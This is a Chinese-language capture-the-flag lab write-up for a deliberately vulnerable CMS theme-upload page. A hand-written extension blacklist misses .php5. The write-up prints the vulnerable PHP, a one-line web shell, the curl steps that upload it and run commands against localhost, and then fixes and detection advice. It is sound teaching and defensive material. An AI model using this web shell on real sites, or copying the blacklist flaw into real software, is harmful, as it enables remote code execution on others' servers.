# WriteUp · 第 02 关 Folio CMS 主题市场

> 设计说明与解题记录，不进题面。

## 1. 关卡信息

| 项 | 值 |
|---|---|
| 系统 | Folio CMS |
| 关卡 | 02 主题市场 |
| 栈 | PHP 8.3.35 / Apache 2.4.69 |
| 镜像 | `upload-labs-next/folio-02:1` |
| 端口 | 127.0.0.1:8082 |
| flag | `/flag`（444，root:root） |
| 目录 | `systems/folio-cms/levels/02-theme-market/` |

## 2. 环境与启动

```bash
cd systems/folio-cms/levels/02-theme-market
LAB_FLAG="flag{local_$(openssl rand -hex 16)}" docker compose -f docker/docker-compose.yaml up -d --build
curl -fsS http://127.0.0.1:8082/healthz.php   # ok
```

Apache 额外启用 `conf-available/theme-legacy.conf`：

```apacheconf
<IfModule mime_module>
    AddType application/x-httpd-php .php5
</IfModule>
```

这是模拟老站点为兼容遗留主题插件而保留的处理器映射。它决定了「哪些扩展名会被执行」，但它不在应用的判断范围内。

## 3. 业务链路

1. `/themes.php`：三块内容 — 已安装主题表格、市场卡片、投稿表单、已提交预览图列表。
2. `POST /theme-submit.php`：接收 `theme_name` 与 `preview`，校验后落盘 `uploads/themes/`，302 回主题页。
3. 列表读取 `uploads/themes/`，图片显示缩略图，其它显示「文件」。

## 4. 相关源码

`src/theme-submit.php`：

```php
const BLOCKED_EXT = ['php', 'php3', 'php4', 'phtml', 'pht'];
...
$name = basename($file['name']);
$ext = strtolower(pathinfo($name, PATHINFO_EXTENSION));
if (in_array($ext, BLOCKED_EXT, true)) {
    back('error=ext');
}
$dir = __DIR__ . '/uploads/themes';
mkdir($dir, 0775, true);
move_uploaded_file($file['tmp_name'], $dir . '/' . $name);
```

## 5. 根因

服务端用一份**手写黑名单**判断扩展名，覆盖了 `php/php3/php4/phtml/pht`，却没有覆盖 `.php5`。而本机 Apache 的处理器映射里，`.php5` 同样交给 PHP 执行。黑名单的覆盖面取决于写它的人记得哪些后缀；执行面取决于运维实际配置了哪些后缀。两者的集合不相等，缺口就是执行点。

用后即毁的类比不成立，这里的要点是：**判定集合与执行集合必须由同一处定义**（也就是白名单 + 单一处理器配置），靠人脑列举一定会漏。

## 6. 复现步骤

```bash
cat > shell.php5 <<'PHP'
<?php echo "RCE:" . shell_exec($_REQUEST['c'] ?? 'id'); ?>
PHP

curl -i -F "theme_name=Folio Noir" -F "preview=@shell.php5;filename=preview.php5" \
  http://127.0.0.1:8082/theme-submit.php
# HTTP/1.1 302 Found
# Location: /themes.php?submitted=preview.php5

curl -sS 'http://127.0.0.1:8082/uploads/themes/preview.php5?c=id'
# RCE:uid=33(www-data) gid=33(www-data) groups=33(www-data)

curl -sS 'http://127.0.0.1:8082/uploads/themes/preview.php5?c=cat%20/flag'
# RCE:flag{...}
```

反例：

```bash
curl -i -F "preview=@shell.php5;filename=blocked.php" http://127.0.0.1:8082/theme-submit.php
# 302 → /themes.php?error=ext
curl -o /dev/null -w '%{http_code}\n' http://127.0.0.1:8082/uploads/themes/blocked.php   # 404
```

提示文案是「该文件类型不允许作为主题预览图提交。」，不含具体后缀，也没有说明过滤实现。

## 7. flag 获取与验证

`checks/solve.sh` 18 项断言全绿：正常投稿（含市场/已安装区块仍在）、`.php5` 接受并执行、`.php` 拒绝且未落盘、无剧透扫描（含量化到错误提示文本）、重置后仍成立。

```bash
LAB_PORT=8082 bash systems/folio-cms/levels/02-theme-market/checks/solve.sh
```

## 8. 修复建议

1. 白名单而不是黑名单：只接受 `jpg/jpeg/png/gif/webp`，其余一律拒绝；`pathinfo` 与 `strtolower` 只用于比对。
2. 落盘时重命名（`bin2hex(random_bytes(8)) . '.' . $safeExt`），丢弃用户文件名，避免任何后缀被下游解释。
3. 投稿目录关闭执行：`php_admin_flag engine off`，或把目录移出 `DocumentRoot`，由控制器按 ID 输出。
4. 处理器映射收敛：站点只保留一个 PHP 处理器配置，删除 `AddType ... .php5` 这类遗留映射；清理后重新审视所有 `AddHandler`/`AddType`。
5. 提交时校验内容：`finfo_file` 真实类型 + `getimagesize` 解码成功，两者都通过才接受。

## 9. 与真实来源的差异声明

- 参考：upload-labs Pass-04/05 的「黑名单漏后缀」机制；PLAN 里本关标注的来源是 HITCON CTF 2018「Why so Serials?」入口段——这一点**未被独立核实**，本关按机制实现，不声称复现该赛题。
- `.php5` 处理器映射来自老部署实践（为兼容遗留代码），不是某个 CVE。
- 界面锚点：WordPress 6.x 后台主题页的信息结构；品牌、文案、代码原创。
- 本关不含 CVE，不声称复现真实产品漏洞。

## 10. 检测与防御视角

- 统计投稿目录里的扩展名分布，`.php5/.phtml` 等非图片后缀出现即告警。
- 比对 Apache 配置里所有 `AddType`/`AddHandler` 与业务白名单的差集，差集就是可执行面。
- 上传目录出现可执行文件的首次 HTTP 访问，是最直接的信号。
